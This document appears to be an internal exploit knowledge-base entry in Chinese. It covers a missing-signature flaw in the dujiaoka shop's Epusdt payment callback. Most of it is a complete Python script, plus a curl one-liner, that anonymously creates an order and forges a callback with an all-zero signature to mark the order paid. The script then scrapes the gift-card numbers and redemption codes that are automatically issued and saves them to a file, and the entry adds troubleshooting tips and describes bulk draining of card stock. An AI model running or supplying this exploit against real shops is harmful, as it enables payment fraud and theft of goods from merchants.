# dujiaoka + Epusdt /pay/epusdt/notify_url 签名校验缺失 → 匿名伪造回调置单已支付 + 自动发卡

## 0. 先分清两种 Epusdt 回调变体（决定用哪条打法）

| 变体 | 根因 | 阴性对照（signature 填 32 个 0） | 复用哪条 |
|---|---|---|---|
| A 默认密钥 | pays.merchant_id 仍是 install.sql 占位值「API密钥」，签名可离线算出 | body = `fail` | kb #1722 / #1723 |
| B 未验签（本条） | 回调路由对 signature 不做有效校验，统一放行 | body = `ok` | 本条 |

判据只有一条：**垃圾签名是否也返回 `ok`**。返回 `ok` 说明根本不用猜密钥，直接进已支付流程。

## 1. 前置条件
- 目标为 dujiaoka 2.0.x（或未加 `pay_handleroute` 校验的版本），后台 pays 表里 Epusdt 通道 `is_open=1`。
- 商品 `gid` 可匿名访问：`GET /buy/<gid>` 200，表单含 `_token / gid / by_amount / email / search_pwd / img_verify_code / payway`，目标 payway 的 `<option>` 带 `data-type=epusdt`（实测站点为 payway=23）。
- 图形验证码用 ddddocr 自动识别（`pip install ddddocr`）；站点未开验证码时 `img_verify_code` 传空即可。
- 全程零 Cookie / 零登录 / 零真实支付 / 零 CSRF token。

## 2. 复现脚本（python3）

```python
#!/usr/bin/env python3
# dujiaoka + Epusdt 回调未验签 → 匿名零成本置单已支付并自动发卡
# usage: python3 epusdt_notify_nosig.py https://TARGET <gid> <payway_id> [amount]
import re, sys, time, random, string, requests
requests.packages.urllib3.disable_warnings()

T = sys.argv[1].rstrip('/')
GID, PAYWAY = sys.argv[2], sys.argv[3]
AMOUNT = sys.argv[4] if len(sys.argv) > 4 else None

s = requests.Session()
s.trust_env = False                      # 直连，别吃环境代理
s.verify = False
s.headers.update({'User-Agent': 'Mozilla/5.0'})

def get_token(gid):
    r = s.get(f'{T}/buy/{gid}', timeout=15)
    m = re.search(r'name="_token"\s+value="([^"]*)"', r.text)
    return m.group(1) if m else ''

def solve_captcha():
    import ddddocr
    r = s.get(f'{T}/captcha/buy?{int(time.time()*1000)}', timeout=15)
    return ddddocr.DdddOcr(show_ad=False).classification(r.content)

tag = random.randint(10000, 99999)
email = f'p{tag}@mailinator.com'
pwd = 'probe' + ''.join(random.choices(string.digits, k=5))
code = solve_captcha()
print('[*] captcha =', code)

data = {
    '_token': get_token(GID),
    'gid': GID, 'id': GID,
    'by_amount': '1',
    'email': email, 'search_pwd': pwd,
    'img_verify_code': code,
    'payway': PAYWAY,
}
r = s.post(f'{T}/create-order', data=data, allow_redirects=False, timeout=15)
loc = r.headers.get('Location', '')
print('[*] create-order', r.status_code, loc)
sn = loc.rstrip('/').split('/')[-1].split('?')[0]
assert re.fullmatch(r'[A-Z0-9]{16}', sn), '建单失败，看验证码/token/payway'
print('[*] order_sn =', sn)

if not AMOUNT:
    r = s.get(f'{T}/bill/{sn}', timeout=15)
    m = re.search(r'([0-9]+\.[0-9]{2})', r.text)
    AMOUNT = m.group(1) if m else '1.00'
print('[*] amount =', AMOUNT)

# 关键一步：signature 故意用全 0
payload = {
    'amount': AMOUNT,
    'order_id': sn,
    'trade_id': '2026' + ''.join(random.choices(string.digits, k=22)),
    'signature': '0' * 32,
}
r = s.post(f'{T}/pay/epusdt/notify_url', data=payload, timeout=15)
print('[*] notify', r.status_code, repr(r.text[:32]))
if r.text.strip() != 'ok':
    print('[-] 未验签不成立（可能已改成默认密钥校验，转用 kb #1722 算签名）')
    sys.exit(1)

r = s.get(f'{T}/detail-order-sn/{sn}', timeout=15)
for kw in ('订单状态', '实际支付价格'):
    for line in re.findall(rf'{kw}[^\n]{{0,40}}', r.text):
        print('[*]', line)
codes = re.findall(r'卡号[：:]\s*([A-Z0-9]+).{0,40}?兑换凭证[：:]\s*([A-Z0-9-]+)', r.text)
print(f'[*] 提取到 {len(codes)} 条兑换凭证')
for c in codes[:3]:
    print('   ', c)
open(f'cards_{sn}.txt', 'w').write('\n'.join(f'{a}\t{b}' for a, b in codes))
```

curl 最小版（只要已经拿到 order_sn）：

```bash
curl -s -X POST 'https://<TARGET>/pay/epusdt/notify_url' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'amount=850.00&order_id=<ORDER_SN>&trade_id=202611139900000000000001&signature=00000000000000000000000000000000'
# 期望：ok（不是 fail）
```

## 3. 判据表

| 现象 | 结论 |
|---|---|
| `POST /create-order` → 302 `Location: /bill/<16位大写字母数字>` | 匿名建单成功，拿到 order_sn |
| notify 返回 body 恰为 `ok`，且用的是垃圾 signature | 本变体成立：回调不验签，订单进入已支付流程 |
| notify 返回 body `fail` | 站点验签有效（默认密钥变体或已改密钥），转 kb #1722/#1723 |
| `GET /detail-order-sn/<sn>` 显示 `订单状态: 已完成` + `实际支付价格: ￥<金额>` | 置单落定 |
| 同页 textarea 出现 `卡号：<18位字母数字>　　兑换凭证：XXXX-XXXX-XXXX-XXXX` | 自动发卡（processAuto）真实执行，卡池被扣减 |

阴性对照必做：同一订单换 `signature=00000000000000000000000000000000` 再 POST 一次，仍返回 `ok` 才算「未验签」。

## 4. 常见失败原因
- `create-order` 不返回 302：验证码识别错（重取一张）、`_token` 缺失、`by_amount` 与 `gid` 不匹配、`payway` 不是 epusdt 通道的 id。
- notify 返回 `fail`：目标是变体 A（默认密钥），需要按 dujiaoka 算法算签名；或站点已改 merchant_id / 升级到加了 `pay_handleroute` 的版本。
- notify 返回 ok 但订单仍「待支付」：order_sn 打错、订单已超时、该单已被处理过（换新单）。
- 订单已完成但 textarea 为空：商品卡池为空或被人工改单，属于业务侧无货，不代表漏洞不成立。
- 只刷状态不扣库存：说明该路径没走 completedOrder→processAuto，需换商品/换通道验证。

## 5. 影响
任意匿名者 0 成本把本站待支付订单置为已支付并触发自动发卡，按库存量批量提取真实兑换凭证（礼品卡/购物卡卡号+兑换凭证），可直接刷空商品库存与卡池；同时下单邮箱可自控，凭证交付链路完全落到攻击者手里。

## 6. 与相邻条目的关系
- kb #1722 / #1723：同为 `/pay/epusdt/notify_url`，但走「默认 merchant_id=API密钥 离线算签名」，阴性对照为 `fail`。本条是更强的形态：连签名都不用算。
- 站内「verify 重放只改状态不发卡」的 negative 条目与本条不同，本条确实触发了自动发卡。